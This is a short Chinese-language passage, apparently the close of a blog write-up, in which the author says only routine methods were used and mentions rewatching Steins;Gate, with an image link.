没啥好总结的了，都是常规方法；补充一张我最近二刷的命运石之门，女主还是经典傲娇（傲娇没救了

![](./images/44.webp)
